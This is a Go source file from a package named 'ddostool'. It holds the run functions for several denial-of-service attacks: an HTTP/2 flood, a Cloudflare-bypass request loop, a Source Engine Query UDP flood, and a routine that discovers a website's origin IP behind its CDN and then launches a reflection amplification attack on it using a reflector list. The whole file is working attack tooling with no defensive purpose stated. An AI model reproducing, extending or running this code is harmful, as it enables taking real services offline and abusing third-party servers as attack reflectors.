// Cr. Vanterion
package main

import (
	"context"
	"fmt"
	"net"
	"time"

	"ddostool/internal/amp"
	"ddostool/internal/cfbypass"
	"ddostool/internal/h2flood"
	"ddostool/internal/harvest"
	"ddostool/internal/origin"
	"ddostool/internal/preset"
	"ddostool/internal/stats"
	"ddostool/internal/util"
)

func harvestRun(ctx context.Context, out string, st *stats.Job) error {
	return harvest.Run(ctx, out, st)
}

func h2Run(ctx context.Context, host, port string, dur int, st *stats.Job) error {
	return h2flood.Run(ctx, host, port, dur,
		preset.Current.H2Threads, preset.Current.H2Streams, st)
}

func cfRun(ctx context.Context, targetURL string, st *stats.Job) error {
	for {
		select {
		case <-ctx.Done():
			return nil
		default:
		}
		status, size, title, err := cfbypass.Probe(ctx, targetURL)
		if err != nil {
			st.Errors.Add(1)
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(2 * time.Second):
			}
			continue
		}
		st.Sent.Add(1)
		st.Bytes.Add(int64(size))
		_ = status
		_ = title
	}
}

func vseRun(ctx context.Context, ip, port string, st *stats.Job) error {
	payload := []byte("\xff\xff\xff\xffTSource Engine Query\x00")
	addr := net.JoinHostPort(ip, port)
	for {
		select {
		case <-ctx.Done():
			return nil
		default:
		}
		conn, err := net.DialTimeout("udp", addr, 5*time.Second)
		if err != nil {
			st.Errors.Add(1)
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(1 * time.Second):
			}
			continue
		}
		conn.Write(payload)
		buf := make([]byte, 4096)
		conn.SetReadDeadline(time.Now().Add(3 * time.Second))
		n, err := conn.Read(buf)
		conn.Close()
		if err != nil {
			st.Errors.Add(1)
			continue
		}
		st.Sent.Add(1)
		st.Bytes.Add(int64(n))
	}
}

func originRun(ctx context.Context, domain, vec, reflFile string,
	dur, thr int, fireAmp bool, st *stats.Job) error {

	for {
		select {
		case <-ctx.Done():
			return nil
		default:
		}

		cands, err := origin.Discover(ctx, domain)
		if err != nil {
			st.Errors.Add(1)
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(5 * time.Second):
			}
			continue
		}
		if len(cands) == 0 {
			st.Errors.Add(1)
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(5 * time.Second):
			}
			continue
		}

		fmt.Printf("  [origin] %d candidates, top=%s (ssl=%v)\n",
			len(cands), cands[0].IP, cands[0].SSL)
		for i, c := range cands {
			if i >= 5 {
				break
			}
			fmt.Printf("    %d. %s -> %s (%s, ssl=%v)\n", i+1, c.Host, c.IP, c.Source, c.SSL)
		}

		if !fireAmp {
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(5 * time.Second):
			}
			continue
		}

		reflLines := util.LoadLines(reflFile)
		if len(reflLines) == 0 {
			st.Errors.Add(1)
			return fmt.Errorf("reflector file empty: %s", reflFile)
		}
		fmt.Printf("  [origin] firing amp %s at %s (refl=%d)\n",
			vec, cands[0].IP, len(reflLines))
		return amp.Run(ctx, vec, reflLines, cands[0].IP, dur, thr, st)
	}
}
